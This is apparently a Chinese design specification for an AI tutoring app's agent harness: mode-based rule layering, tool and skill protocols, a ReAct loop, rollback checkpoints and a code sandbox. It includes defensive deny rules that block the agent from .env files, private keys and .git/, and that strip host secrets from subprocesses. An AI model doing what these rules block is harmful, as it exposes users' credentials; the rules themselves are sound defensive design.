# 专项子方案 10：Agent Harness 工程内核与本地项目实战设计

| 文档属性 | 内容说明 |
|---|---|
| **隶属总框架** | [知络总架构与板块规划书](../总架构与板块规划书.md) |
| **分工定位** | 负责 4 层正交规则裁决、`T1–T5` 物理白名单模板、Tool/Skill 四协议与程序性技能老化治理、有状态 ReAct 主循环（并发只读/步间插话/代码沙箱反思/专家子会话/单轮快照回滚）、对话内嵌代码题与配对远控沙箱、三层扩展工坊、单会话「工程项目模式」红绿对比协同工作台，以及 8 大工程护栏（Phase 2 落地 D.1–D.6，Phase 5 按需保留 D.7–D.8） |
| **当前状态** | `[部分落地]`（核心 ReAct 循环、4 层规则、`T1–T5` 模板、Checkpoints、单深度子会话、MCP 客户端与评测回放已落地；`instructions.py`、`diagnostics.py`、`permissions.py`、`plan_state.py` 4 个护栏模块已独立编写待 Phase 2 接主循环；`active_project_workspace` 单会话迁移、红绿差异卡确认、`.git/` 与 `tutor`/`quiz`/`reading` 改盘锁、`api/media.py` `T1–T5` 旁路消除及配对远控加密沙箱待按第 11 节收口） |
| **核心代码范围** | [agent.py](../../backend/app/harness/agent.py)、[assembler.py](../../backend/app/harness/assembler.py)、[prompts.py](../../backend/app/harness/prompts.py)、[protocol.py](../../backend/app/harness/protocol.py)、[tools.py](../../backend/app/harness/tools.py)、[plugins.py](../../backend/app/harness/plugins.py)、[hooks.py](../../backend/app/harness/hooks.py)、[mcp_client.py](../../backend/app/harness/mcp_client.py)、[project_workspace.py](../../backend/app/harness/project_workspace.py)、[code_runner.py](../../backend/app/harness/code_runner.py)、[checkpoints.py](../../backend/app/harness/checkpoints.py)、[seed.py](../../backend/app/harness/seed.py)、[instructions.py](../../backend/app/harness/instructions.py)、[diagnostics.py](../../backend/app/harness/diagnostics.py)、[permissions.py](../../backend/app/harness/permissions.py)、[plan_state.py](../../backend/app/harness/plan_state.py)、[eval_suite.py](../../backend/app/harness/eval_suite.py)、[replay.py](../../backend/app/harness/replay.py)、[main.py](../../backend/app/main.py)、[api/harness.py](../../backend/app/api/harness.py)、[api/chat.py](../../backend/app/api/chat.py)、[api/system.py](../../backend/app/api/system.py)、[api/media.py](../../backend/app/api/media.py)、[project_panel.js](../../frontend/js/project_panel.js)、[studio_harness_panel.js](../../frontend/js/studio_harness_panel.js)、[chat_inspector_panel.js](../../frontend/js/chat_inspector_panel.js)、[markdown.js](../../frontend/js/markdown.js)、[chat_view.js](../../frontend/js/chat_view.js) |
| **最后核验日期** | 2026-12-13（基于仓库源码核验与 2026-12-13 公开版规划校准定稿；后端全量回归 `pytest -q` 基线 22 文件 210/210 通过，约 30s；全部接口、行号与参数默认值均已对照源码核验） |
| **关联子方案** | [01 今日与对话联动](./01_今日与对话双向联动设计.md)、[04 练习与代码沙箱](./04_练习测评、错题闭环与代码沙箱设计.md)、[06 记忆与上下文工程](./06_记忆系统与上下文工程设计.md)、[08 联网搜索与抓取](./08_联网搜索与网页内容抓取引擎设计.md)、[09 模型与预算控制](./09_模型服务、任务路由与Token预算控制设计.md)、[11 预设习惯与表达规范](./11_AI_Agent预设、分学科习惯与文字表达规范.md)、[19 全站可调参数字典](./19_全站可调参数总字典与场景调优手册.md)、[20 安全隐私与质量门禁](./20_安全隐私纵深、测试评测与工程质量门禁设计.md)、[21 问题全量汇总](./21_项目问题与错误全量汇总.md) |

---

## 1. 目标与验收效果

**一句话目标**：构建一套「日常学习轻量无干扰、工程实战显式可控、全链路规则可裁决可回滚可评测」的 Agent Harness 工程内核，支撑知络多模式教学与本地代码项目边做边教。

**可测量的最终验收效果**：

1. **规则裁决与槽位隔离 100% 确定性（以单测与评测集实测）**：全站 `SCENARIO_SPECS` 全部收口至 `T1–T5` 白名单模板（补全 `tutor` / `feynman` / `reading` 只读场景并消除 [api/media.py](../../backend/app/api/media.py) 等直接拼接提示词旁路）；`feynman` 锁定写/委派工具，`tutor` / `quiz` / `reading` 模式下硬禁用磁盘工程修改；跨模板未授权槽位物理拦截并记入 `blocked_slots`。
2. **静态前缀冻结与 `plan_state` 末尾锚点协同**：默认协议 `hybrid_bc` 常驻核心工具维持 10 项（`feynman` 下为 3 项，总运行时常驻工具 `<12` 项），30 项冷工具与全部外部 MCP 工具经 `discover_extra_tools` 按需解锁；双轮上下文压缩后静态 `system` 与排序后的 `tools` 列表保持字节级一致（SHA-256 相等）；Phase 2 正式接入的 `plan_state.py`（`D.6`）仅挂在对话历史末尾检查点锚点，日常单问隐身、3 步及以上复杂学习或工程任务顶部轻量折叠展示，支持跨端及压缩断后续跑且零击穿冻结静态前缀。
3. **工具执行低延迟高韧性**：连续只读 `auto` 工具（25 项白名单）按批通过 `asyncio.gather` 并发执行；全部工具受单次超时保护（默认 `15s`，联网 `18s`，MCP/沙箱 `20s`，项目检查 `45s`，子会话 `60s`）；LLM 瞬态错误（429/502/503/超时）自动重试 2 次并支持主备降级；`diagnostics.py` 接入后大输出自动溢写 `spill_id` 并附写后语法诊断。
4. **单会话工程隔离、红绿差异确认与一键撤回**：`active_project_workspace` 收口至单个「工程项目模式」对话 `meta`，仅作用于用户勾选的文件；修改前在对话内渲染直观红绿差异对比卡并经用户点击确认后写盘（附本会话放行项），写入前落盘首态快照至 `run_checkpoints`，`POST /api/chat/runs/{run_id}/revert` 在 `<200ms` 内无损恢复修改并删除本轮新建文件。
5. **内嵌代码题、安全边界与配对远控加密沙箱**：对话内 `quiz` 卡片支持直接展开编写并通过 `POST /api/harness/code/check` 跑沙箱验算；路径规范化与 `permissions.py` 硬屏蔽 `.env`、私钥与 `.git/`；MCP `stdio` 子进程剥离宿主密钥环境变量；未配对外部请求及沙箱外任意本机命令严格返回 HTTP `403`，完成扫码配对与端到端加密信封认证的手机可在白名单范围内触发桌面隔离沙箱内的 `/api/harness/code/check`。
6. **回归门禁快速确定**：`eval_suite.py` 离线确定性回归在 `<1.5s` 内完成（当前 18 项离线 + 2 项真模型共 20 项，Phase 2 扩至 `28+` 项离线全绿，覆盖 `plan_state` 续跑、白板多技能融合、工程红绿隔离与前缀缓存零偏移）；`replay.py` 支持 JSONL 会话录制回放并输出 OpenAI 与 Anthropic 双线缆请求体快照。

---

## 2. 子架构与数据流

```mermaid
flowchart TB
    subgraph Ortho["四层正交规则与 T1-T5 物理白名单 (prompts.py + assembler.py + learner.py)"]
        L1["L1 场景模式 (最高权): chat / tutor / feynman / quiz / reading"]
        L2["L2 分学科习惯: 5-8 受控核心槽位 + 规则统计注入 (<=240 tok), 按 L1 屏蔽冲突项"]
        L3["L3 纯语气人设: 仅管说话口吻, 受 L1 约束"]
        L4["L4 客观边界: 严格度 + 表达规范 + 分层指令发现 (D.1 instructions.py)"]
        WL["T1-T5 白名单裁剪 (assembler.py: 全场景收口, 消除 api/media.py 旁路)"]
    end

    subgraph Proto["Tool / Skill 协议与扩展池 (protocol.py + tools.py + plugins.py + mcp_client.py)"]
        CORE["核心常驻工具 (hybrid_bc: 10 项严格 Schema + 技能 Discovery 目录)"]
        COLD["冷工具延迟发现池 (30 项内置冷工具 + 7 插件工具 + 自定义工具 + MCP 外部工具)"]
        SKILL["程序性技能库 (8 内置 + SKILL.md + 多选协同不互斥 + 14/30 天老化治理)"]
    end

    subgraph Loop["有状态 ReAct 主循环与 Phase 2 护栏 (agent.py + hooks.py + plan_state.py)"]
        CTX["静态冻结前缀 (static + learner_static + frozen_memory) + 动态尾部"]
        PLAN["D.6 plan_state.py (Phase 2): 末尾检查点锚点 + 3 步+任务顶部折叠"]
        REACT["流式生成 -> 表达清洗 -> 内嵌代码题与沙箱反思 -> 步间插话队列"]
        EXEC["工具执行器: 只读并发批 / D.4 四层权限 / 超时刹车 / D.2 spill_id 与语法诊断"]
        HOOK["6 事件有序钩子 (session_start / before_tool / after_tool / after_turn / session_end / note_saved)"]
        CKP["run_checkpoints 单轮首态快照与一键回滚"]
    end

    subgraph Proj["单会话工程项目模式与加密远控沙箱 (project_workspace.py + permissions.py)"]
        BOUND["单会话 meta 绑定 + 用户勾选文件范围 + 硬封 .env / 私钥 / .git/"]
        DIFF["红绿差异对比卡确认 + 本会话放行 + tutor/quiz/reading 禁用磁盘工程修改"]
        REMOTE["配对加密信封 -> 桌面隔离沙箱 /api/harness/code/check (沙箱外一律 403)"]
    end

    L1 --> L2 --> L3 --> L4 --> WL --> CTX
    CORE <--> COLD
    SKILL --> CORE
    CORE --> CTX
    CTX --> REACT --> EXEC --> HOOK
    PLAN -.->|"仅挂末尾锚点, 零击穿静态前缀"| REACT
    EXEC -.->|"工程会话按需升热"| BOUND --> DIFF --> CKP
    REACT -.->|"内嵌代码卡片"| REMOTE
    EXEC --> CKP
```

**数据流与分层职责说明**：

1. **静态冻结、`plan_state` 末尾锚点与动态分离**：`prompts.build_static()` 生成的系统提示词、`learner_static`、`frozen_memory_static` 与按名称排序后的 `tool_specs` 组成整会话稳定的 KV 缓存前缀；本轮检索结果、跨会话摘要、多选共存的 `<turn_skills>`（含「分步白板」与深度文本、RAG `[n]` 协同）及工程结构块均拼入 `system_dynamic`；`plan_state.py`（Phase 2 正式纳入）仅作为对话历史末尾检查点锚点（`format_plan_anchor()`）传入，保持前段静态前缀逐字节稳定。
2. **协议裁剪与渐进披露**：默认 `hybrid_bc` 仅向模型下发 10 项核心工具与精简技能目录（`name + 触发场景`）；模型按意图调用 `load_skill` 拉取教学细则，或调用 `discover_extra_tools` 按需解锁 30 项冷工具与外部 MCP 工具。
3. **执行护栏与可逆写入**：工具调度先合并 L1 模式策略（`tutor`/`quiz`/`reading`/`feynman` 锁定磁盘工程写入）与 `permissions.evaluate_permission()` 4 层规则（硬屏蔽 `.env`/私钥/`.git/`），连续只读 `auto` 工具并行执行，写工具与审批工具严格串行，经红绿差异对比卡确认并落盘 `run_checkpoints` 以支持一键撤回。
4. **单会话工程隔离与配对沙箱**：日常学习以纯净学习态运行；「工程项目模式」由单个对话 `session.meta` 显式绑定目录并勾选目标文件；对话内嵌可展开代码题及配对手机通过加密信封发起的远控代码检查统一进入 `code_runner.run_code_sandbox` 隔离沙箱执行。

---

## 3. 功能规格与情节流程

### 3.1 四层正交规则裁决与 `T1–T5` 物理白名单模板 `[部分落地]`

目的：通过确定性优先级矩阵和物理槽位白名单，确保教学模式流程、分学科习惯、语气人设与全站各类辅助 AI 任务互不串味，并在 `tutor` / `quiz` / `reading` 模式下锁定磁盘工程修改。

- **触发**：每次主对话轮次启动（`POST /api/chat/sessions/{sid}/send`）、模式切换（`PUT /api/chat/sessions/{sid}`）或全站任意辅助 AI 任务（出题、批改、笔记精读、深度总结、目标拆解、周报点评、网课总结与答疑、工具提取）组装提示词时触发。
- **流程**：
  1. 前端在对话页模式选择器（[chat_view.js](../../frontend/js/chat_view.js) `openModePicker`）调用 `PUT /api/chat/sessions/{sid}` 更新 `mode`（`chat` / `tutor` / `feynman` / `quiz` / `reading`）；后端 `api/chat.py` 在 `session.meta.pending_mode_switch` 记录切换前模式。
  2. 新一轮执行 `agent.run_turn()`（[agent.py:1411-1423](../../backend/app/harness/agent.py#L1411-L1423)）消费 `pending_mode_switch`，调用 `prompts.build_mode_switch_notice()`（[prompts.py:438-453](../../backend/app/harness/prompts.py#L438-L453)）生成一次性作废与进入说明，写入消息 `meta.mode_switch_notice` 并推送 `mode_switched` SSE 事件。
  3. 规则裁决严格按 `L1 > L2 > L3 > L4` 执行：
     - **L1（场景模式）**：[prompts.py:272-393](../../backend/app/harness/prompts.py#L272-L393) `MODE_PRESETS` 管控流程与工具权限覆盖：`feynman` 置 `read_only=True` 并锁定 10 项写/委派工具与 4 类子代理角色；`tutor` 锁定 `write_practice_file`；`quiz` 将 `write_practice_file` 设为 `ask`；`reading` 锁定 3 项代码/项目写工具与 `solver` 子代理。Phase 2 在 `tutor` / `quiz` / `reading` 模式下统一补充 `edit_project_file` 与 `run_project_check` 的硬禁用锁，与 `feynman` 一致保持磁盘工程文件只读安全。
     - **L2（分学科习惯）**：[learner.py:559-736](../../backend/app/learn/learner.py#L559-L736) `teaching_instruction()` 当前按存储启用上限（`global <= 3`、单科 `<= 4`、总计 `<= 32`）经 `_select_active_habits()` 筛选注入（单科 `<= 3` + 通用 `<= 2`、去重 `<= 5` 条、整段 `MAX_INSTRUCTION_TOKENS = 240`）；Phase 3 按 2026-12-13 方案收敛为受控 `5–8` 个核心习惯槽位 + 规则统计注入（见 [11 号子方案](./11_AI_Agent预设、分学科习惯与文字表达规范.md)），并在 `feynman`/`quiz`/`reading` 模式下继续屏蔽抢讲、发散类比与代码规范等冲突项。
     - **L3（纯语气人设）**：[prompts.py:601-607](../../backend/app/harness/prompts.py#L601-L607) 在 `feynman`/`quiz`/`reading` 模式下向人设尾追 L1 优先声明，限定人设仅影响说话口吻。
     - **L4（客观边界）**：装配语言规范（`zh-CN`/`en`/`ja`）、`expression.SYSTEM_EXPRESSION_RULES`、资料严格度（`strict`/`balanced`/`free`）与防编造条款。
  4. 非主对话的全部业务场景统一调用 `assembler.build_scenario_prompt()`（[assembler.py:240-319](../../backend/app/harness/assembler.py#L240-L319)），按 `SCENARIO_SPECS` 映射到 `T1–T5` 模板（`T1` 允许 6 槽、`T2` 仅 `learner+evidence`、`T3` 仅 `learner+logic_dag+evidence`、`T4` 仅 `learner+summary+evidence`、`T5` 仅 `evidence` 且省略表达规范），未授权槽位物理丢弃并记录于 `AssembledPrompt.blocked_slots`。Phase 2 补全 `tutor` / `feynman` / `reading` 只读场景注册（消除当前 `eval_suite.py:93` 回退 `chat` 的缺口），同时将 [api/media.py:393](../../backend/app/api/media.py#L393) `/generate` 等直接拼接提示词的旁路全部收口进 `assembler.py` 白名单模板（`api/media.py` 全部 AI 调用按 2026-12-13 校准迁入 `T2`）。
- **用户可见效果**：切换对话模式后弹出轻量提示「已切换模式：……」；进入费曼模式时 AI 严格以提问同学身份听讲，在 `tutor`/`quiz`/`reading` 下尝试改写磁盘工程文件时系统在工具折叠区直接返回模式锁定提示；批改习题、网课辅助或生成总结笔记时输出客观凝练，不混入口头闲聊与无关对话记忆。
- **数据写回**：`sessions.mode`、`sessions.meta.pending_mode_switch`、`messages.meta.mode_switch_notice`；前端消费 SSE 事件 `mode_switched`。
- **验收标准**：运行 `pytest backend/tests/test_context_architecture.py -q`，5 项测试全绿；Phase 2 补齐全场景注册与消除旁路后，`eval_suite.py` 覆盖 `tutor`/`feynman`/`reading` 只读场景与 `api/media.py` `T2` 物理隔离断言，且 `tutor`/`quiz`/`reading` 均拦截 `edit_project_file`。

---

### 3.2 Tool / Skill 四协议装配与程序性技能老化治理 `[部分落地]`

目的：通过渐进披露与严格 JSON Schema 控制常驻工具体积，在保障 KV 缓存高命中的同时让技能体系随学习周期自我进化与自动瘦身。

- **触发**：用户在「设置 → 扩展能力 → 技能与协议」切换协议模式（`PUT /api/harness/settings`）、编辑/测试技能（`/api/harness/skills*`），或在对话中由模型调用 `load_skill`、`discover_extra_tools`、`manage_skill`，以及后端启动时 `seed.on_startup()` 自动巡检。
- **流程**：
  1. 前端 [studio_harness_panel.js:949-1140](../../frontend/js/studio_harness_panel.js#L949-L1140) 读取 `GET /api/harness/protocols` 与 `GET /api/harness/skills`，支持切换 4 种协议（`hybrid_bc`、`baseline_a`、`progressive_b`、`strict_schema_c`）、启停与 CRUD 技能、实时输入样本句调用 `POST /api/harness/skills/match` 测试触发命中。
  2. 对话每轮由 `agent.py:1451-1619` 读取 `harness_protocol`（默认 `hybrid_bc`），调用 `protocol.build_protocol_tool_specs()`（[protocol.py:617-694](../../backend/app/harness/protocol.py#L617-L694)）构建工具列表并按名称排序：
     - `hybrid_bc`（默认）：10 项核心工具（全部 `additionalProperties: false` 严格 Schema）+ 精简技能 Discovery 目录（覆盖 SQLite 启用技能、`skills/<id>/SKILL.md` 开放格式及插件技能）+ 30 项 `COLD_TOOL_CATALOG` 与插件/自定义/MCP 工具延迟发现。
     - `baseline_a`：全量工具直出 + 关键词正则命中技能正文整段注入动态块。
     - `progressive_b`：10 项核心工具（非严格 Schema）+ 渐进目录 + 冷工具延迟发现。
     - `strict_schema_c`：9 项严格 Schema 工具（含 `discover_extra_tools`，不含 `load_skill`）+ 极简路由规则 `build_strict_routing_section()`。
  3. 用户勾选多套快捷技能（如同时启用「分步白板」「数学推导」「代码讲解」「资料精读」）时，所有激活技能正文均并列注入 `<turn_skills>` 动态块（[agent.py:1506-1546](../../backend/app/harness/agent.py#L1506-L1546)），保持多技能与深度正文、RAG `[n]` 及内嵌代码题在同一回答流协同工作而不互斥覆盖，也不改动静态系统前缀；模型主动调用 `load_skill` 时，后端调用 `protocol.touch_skill()` 递增 `use_count` 并更新 `last_used`，推送 `skills_active` SSE 展示技能胶囊。
  4. 模型调用 `discover_extra_tools` 解锁冷工具后，将其加入当轮 `tool_specs` 供下一步直接调用；解锁 `web_search` 时自动配套解锁 `web_fetch`（反之亦然，[tools.py:1040-1046](../../backend/app/harness/tools.py#L1040-L1046)）。用户输入 `/tool <工具名>` 时直接提前升热该工具。
  5. 程序性技能治理：模型经冷工具 `manage_skill` 执行 `create / patch / archive / restore / list`，受 `SKILL_MAX_CHARS = 2400` 硬字数上限保护且锁定全部内置技能；应用启动（[seed.py:185](../../backend/app/harness/seed.py#L185)）或调用 `POST /api/harness/skills/curate` 执行 `protocol.curate_stale_skills()`，对非内置技能满 `14` 天未用标记 `stale`、满 `30` 天自动 `archived` 并停用。
- **用户可见效果**：对话中模型加载技能后，消息流上方浮现紧凑「已激活技能」胶囊；设置页切换协议后即时保存并提示；技能列表展示来源、状态与启用开关；未命中任何技能的普通提问零额外技能正文开销。
- **数据写回**：`settings`（键 `harness.harness_protocol`）、`skills` 表（`use_count`、`last_used`、`status`、`enabled`）、`skills/<id>/SKILL.md`（只读发现）；SSE 事件 `skills_active`。
- **验收标准**：
  1. `build_protocol_tool_specs("hybrid_bc", mode="chat", ...)` 返回 `<=10` 项核心工具，且 `web_search` 解锁自动附带 `web_fetch`。
  2. `manage_skill` 创建 `>2400` 字技能或修改内置技能均返回 `ok=False`；运行 `test_procedural_skill_manage_and_aging_curation` 全绿。
  3. 缺口项（标 `[部分落地]` 原因）：`memory` 工具在 V5/V6 中绕过 `adapt_teaching_habit` 锁与 L1 模式（`KW-094`），以及 `_strict_schema` 可选字段兼容性（`KW-089`）已列第 11 节待办。

---

### 3.3 有状态 ReAct 主循环、只读并发与步间插话 `[已落地]`

目的：驱动对话轮次完成多步推理、并发只读检索、权限等待、瞬态重试降级、缓存安全压缩与中途纠偏。

- **触发**：用户在对话页发送消息（`POST /api/chat/sessions/{sid}/send`）、重新生成（`/regenerate`）、编辑重发（`/edit`）、生成中发送插话（`POST /api/chat/runs/{run_id}/steer`）或点击停止（`POST /api/chat/runs/{run_id}/cancel`）。
- **流程**：
  1. **入队与上下文装配**（[agent.py:1327-1648](../../backend/app/harness/agent.py#L1327-L1648)）：创建 `RunState` 注册到 `RUNS[run_id]`；展开 `/命令` 与附件 `<uploaded_file>`；首次运行执行 `session_start` 钩子；调用 `ctxeng.build()` 构建静态冻结前缀与动态块；调用 `load_history()` 按 `keep_tool_results=2`、`65%` 微压缩门槛与 `compact_threshold=0.8` 装载历史与 6 栏检查点摘要，并在 `build_checkpoint_message()`（或历史尾段检查点）按需附着 `plan_state.format_plan_anchor()`（Phase 2 接入）以维持压缩与跨端续跑，保持前段静态前缀不变。
  2. **流式推理与重试降级**（[agent.py:1658-1701](../../backend/app/harness/agent.py#L1658-L1701)、[registry.py:849-1060](../../backend/app/providers/registry.py#L849-L1060)）：循环上限 `max_steps`（默认 `6`）；LLM 层对 429/502/503/网络超时自动按 `(0.55s, 1.35s)` 抖动重试最多 2 次，首包未产出前支持自动切换备选模型；输出剥离 `<think>` 后经 `expression.sanitize_learner_text()` 规则清洗，如有修订推送 `text_replace` SSE 覆盖流式文本。
  3. **只读并发与串行审批调度**（[agent.py:1803-1971](../../backend/app/harness/agent.py#L1803-L1971)）：
     - 为每个 `tool_call` 计算参数签名 `sig_key` 统计同参调用次数 `dup_cnt`（第 2 次附温和提示，第 3 次拦截并推送 `loop_detected`）。
     - 连续满足 `tools.is_read_only(name) and policy == "auto" and dup_cnt < 3`（25 项只读白名单）且批长 `>=2` 的工具，先依次过 `before_tool` 钩子（`ctx.veto` 可单条拦截），剩余项经 `asyncio.gather(..., return_exceptions=True)` 并发执行。
     - 写工具、非只读工具或 `policy == "ask"` 严格串行执行；`ask` 工具挂起 `asyncio.Future`（超时 `300s`），推送 `permission` SSE，等待前端 `POST /api/chat/runs/{run_id}/approve` 唤醒。
     - 全部工具经 `tools.execute()`（[tools.py:325-333](../../backend/app/harness/tools.py#L325-L333)）套用 `asyncio.wait_for` 超时熔断（默认 `15s`，细分见第 6 节），结果落盘 `traces` 并触发 `after_tool` 钩子。
  4. **步间插话纠偏（Mid-Turn Steering）**（[agent.py:63-70, 1789-1798, 1976-1982](../../backend/app/harness/agent.py#L1789-L1798)）：流式运行期间用户通过输入框追加发送时，前端 [chat_view.js:3753-3755](../../frontend/js/chat_view.js#L3753-L3755) 调用 `POST /api/chat/runs/{run_id}/steer` 将文本（上限 1,200 字）写入 `st.steer_queue`；本步工具执行完毕或本步文本结束且未满 `max_steps` 时，自动将插话落库并拼入下一推理步，推送 `steered` SSE，完整保留已检索的工具上下文。
  5. **收尾联动与计量**（[agent.py:1986-2074](../../backend/app/harness/agent.py#L1986-L2074)）：推送 `sources`、`run_checkpoints`，执行 `after_turn` 钩子链、可选事后核查 `verify_answer`、零额外小模型联动 `_sync_chat_to_daily_and_graph()`，最后持久化 `usage_payload` 并推送 `usage`、`daily_dirty`、`habit_updated`、`done`。
- **用户可见效果**：思考过程与全部工具调用合并展示在纯灰可折叠区，并发工具并行完成；遇 `ask` 工具在消息区弹出「工具权限确认」卡片（含参数 JSON 与允许/否决双按钮，提交后状态切为已允许执行或已否决执行）；生成中途发送补充要求时顶部状态条切为「已收到中途补充，正在调整方向…」并弹出提示，继续基于已有检索结果调整输出；点停止按钮立即中止并显示已生成部分。
- **数据写回**：`messages`、`sessions`（`summary`、`meta.context_usage`、`meta.frozen_prefix`、`meta.compacted_upto`）、`traces`；SSE 事件流 `run`、`user_message`、`mode_switched`、`context`、`skills_active`、`text`、`text_replace`、`tool_call`、`permission`、`tool_result`、`loop_detected`、`code_reflection`、`steered`、`compacted`、`sources`、`run_checkpoints`、`guard`、`citations`、`expression_guard`、`verify`、`title`、`usage`、`daily_dirty`、`habit_updated`、`notice`、`error`、`cancelled`、`done`。
- **验收标准**：`test_parallel_readonly_tools_and_timeout_guard` 验证 2 个 0.12s 只读工具并发总耗时 `<0.22s`、超时工具返回「工具执行超时」；`test_mid_turn_steering_injects_between_steps` 验证插话在步间生效；`test_llm_transient_retry_and_fallback` 验证 429/503 重试降级而 401 立即报错。

---

### 3.4 写操作单轮快照检查点与一键回滚 `[已落地]`

目的：在 AI 写入笔记、练习代码或本地项目文件前自动保存修改前原始快照，提供单轮粒度的一键无损撤回安全网。

- **触发**：AI 在对话轮次内调用 `create_note`、`update_note`、`append_note`、`write_note_outline`、`write_practice_file` 或 `edit_project_file` 时自动触发快照登记；用户点击消息底部「↶ 撤回本轮修改 (N 项)」按钮触发回滚。
- **流程**：
  1. 写前登记（[checkpoints.py:43-151](../../backend/app/harness/checkpoints.py#L43-L151)）：检查 `_already_recorded(run_id, kind, path)` 确保同轮同一路径多次修改仅保留首次写入前原态；将 `kind`（`note` / `practice_file` / `project_file`）、`path`、`existed`（0 或 1）与 `before_content` 插入 `run_checkpoints` 表。
  2. 轮次结束时 [agent.py:1989-1992](../../backend/app/harness/agent.py#L1989-L1992) 调用 `checkpoints.list_run_checkpoints(run_id)`，若非空则推送 `run_checkpoints` SSE；前端 [chat_view.js:2552-2554, 4042-4044](../../frontend/js/chat_view.js#L2552-L2554) 缓存至 `st.runCheckpoints[runId]` 并在对应回答下方渲染撤回胶囊按钮（悬停提示列出受影响文件路径）。
  3. 用户点击 `[data-revert-run]`（[chat_view.js:5002-5023](../../frontend/js/chat_view.js#L5002-L5023)），调用 `POST /api/chat/runs/{run_id}/revert`。
  4. 后端 `checkpoints.revert_run(run_id)`（[checkpoints.py:179-248](../../backend/app/harness/checkpoints.py#L179-L248)）按 `created DESC` 逆序遍历 `reverted=0` 记录：`existed=1` 写回 `before_content`，`existed=0` 删除新建文件/笔记，逐条置 `reverted=1`，返回 `{ok, restored, deleted, count, errors, message}`。
- **用户可见效果**：凡本轮发生文件/笔记写入，回答底部出现「↶ 撤回本轮修改 (N 项)」胶囊；点击后按钮短暂禁用，`<200ms` 内弹出 Toast「已撤回本轮修改（恢复 X 项，移除新建 Y 项）」并隐藏已撤回胶囊；目标笔记或本地项目文件即时恢复写入前内容。
- **数据写回**：SQLite `run_checkpoints` 表；磁盘 `vault/*.md`、`data_dir/workspace/*` 或已绑定本地项目文件。
- **验收标准**：运行 `test_run_checkpoints_and_one_click_revert` 与 `test_project_workspace_cobuild_tools_and_checkpoints`，验证更新还原内容逐字节相等、新建文件被清除、二次重复调用返回 `ok=False` 且无报错。

---

### 3.5 有限代码沙箱反思闭环、内嵌代码题卡片与配对远控沙箱 `[部分落地]`

目的：对 AI 输出的可执行代码提供有限次自动沙箱验错自修，同时通过深度锁定为 1 的专家子会话隔离复杂推导、检索或审稿任务，并在对话流内直接提供可展开作答的代码题卡片与配对手机加密远控沙箱执行通道。

- **触发**：
  - 代码反思：当轮无工具调用且模型回复含可执行代码围栏（12 种语言），满足会话配置了 `code_test_cases`、本轮曾出现失败代码检查或开启 `auto_code_reflection` 开关，且 `verify_code_snippet` 有效策略为 `auto` 时自动触发。
  - 专家子会话：模型经 `discover_extra_tools` 解锁并调用 `delegate_subsession(role, task)`。
  - 对话内嵌代码题：模型输出含 `language` / `starter_code` 或代码题干的 ` ```quiz ` 块（[prompts.py:38](../../backend/app/harness/prompts.py#L38)），由 [markdown.js:1333-1348](../../frontend/js/markdown.js#L1333-L1348) `detectQuestionCodeContext()` 自动识别并渲染可展开的「边看题边写代码试运行」抽屉；或由 [chat_inspector_panel.js:101-133](../../frontend/js/chat_inspector_panel.js#L101-L133) `maybeAutoTriggerCodePractice()` 备好配套代码练习卡片。
  - 手机配对远控沙箱：手机与桌面通过 mDNS / 扫码配对建立应用层端到端加密信封后，在手机端代码卡片或代码练习台点击「运行代码」。
- **流程**：
  1. **代码反思闭环**（[agent.py:1704-1776](../../backend/app/harness/agent.py#L1704-L1776)）：`_extract_runnable_code_fence()` 提取回复中最后一个受支持语言围栏 → 在线程中执行 `code_runner.run_code_sandbox()` → 若通过推送 `code_reflection(ok=True)`；若失败（且 `stage != "runtime_missing"`）且 `code_reflections < min(2, max_code_reflections)` 且 `step + 1 < max_steps`，构造 `_format_learning_sandbox_feedback()`（在 `tutor`/`quiz`/`feynman` 模式重点指出卡点并保留学生自主修改节奏），以虚拟 `ToolCall` 注入历史并进入下一步重修；耗尽次数时推送 `code_reflection(ok=False, exhausted=True)`。
  2. **专家子会话委派**（[tools.py:683-797](../../backend/app/harness/tools.py#L683-L797)）：校验 `cur_depth < MAX_SUBAGENT_DEPTH (1)`（超深直接返回深度限制提示）；按 `role`（`solver` / `researcher` / `critic` / `quizmaster`）创建独立子会话并写入 `meta: {parent_session_id, subagent_role, subagent_depth: 1}`；`researcher` 角色预执行 `search_kb(k=4)` 获取证据；单次调用 `llm_for("chat").complete()` 并通过 `_normalize_subsession_sections()` 强制规范为 `### 结论 / ### 依据 / ### 不确定处` 三小节，经 `expression.sanitize_learner_text()` 清洗后落库并返回主会话。
  3. **对话内嵌可展开代码题与沙箱验算**（[markdown.js:1160-1190,1333-1348](../../frontend/js/markdown.js#L1160-L1190)、[code_runner.py](../../backend/app/harness/code_runner.py)）：在对话 `quiz` 卡片内通过 `buildCodePrecheckHTML()` 嵌入 `compact: true` 的轻量编辑器，支持切换 16 种语言、传入 STDIN / 用例调用 `POST /api/harness/code/check` 跑通 `run_code_sandbox()`（Python `python -I -B`、C/C++/Java/C# SHA-256 编译缓存、SQL 内存库 2.5s 中断器，单次超时 4.5s），并支持一键点击「请 AI 帮我看代码」把当前代码与最近运行结果带回对话流继续诊断；同时将随堂测验保存动作收敛至草稿箱确认后入正式题库。
  4. **配对手机加密信封远控沙箱（Phase 4 对齐 ADR 0001 / ADR 0003）**：当前实码 [main.py:59-97](../../backend/app/main.py#L59-L97) 对所有非本机回环请求 `/api/harness/code/check` 统一返回 HTTP `403`。Phase 4 在完成 mDNS / 扫码配对与 `kwdev_*` 令牌签发后，允许携带有效应用层端到端加密信封与设备令牌的已配对手机在桌面隔离沙箱边界内触发 `POST /api/harness/code/check`（复用 `code_runner.run_code_sandbox()` 全部超时、内存与输出截断限制）；未配对外部请求以及任何试图在沙箱外执行本机命令（如 `POST /api/harness/tools/{name}/run` 等越界入口）的请求一律严格返回 HTTP `403`。
- **用户可见效果**：代码自修期间折叠区显示沙箱验算工具条与第 1/2 次反思状态，最终直接呈现验证通过的代码或明确指出失败用例与原因；委派子会话时折叠区显示 `[子会话 #<id> · 角色名]` 与三段式结构化结果；在对话中遇到编程题时可就地展开代码编辑框写码试跑，连上已配对电脑的手机亦可远程跑通隔离沙箱内的多语言编译校验。
- **数据写回**：`sessions`（子会话记录）、`messages`（子会话消息与主会话反思工具记录）、`kw_quiz_states_v1`（前端作答与代码草稿态）；SSE 事件 `code_reflection`。
- **验收标准**：`test_code_sandbox_reflection_loop_fixes_code_and_caps_retries_with_learning_guidance` 验证自动修复通过且反思上限严格封顶 2 次；`test_subsession_three_sections_critic_rules_and_max_depth_guard` 验证三小节输出完整性与深度 1 嵌套拦截；Phase 4 配对加密信封请求 `/api/harness/code/check` 仅在合法配对且沙箱参数合法时返回 HTTP `200`，未配对请求与沙箱外任意命令请求返回 HTTP `403`。

---

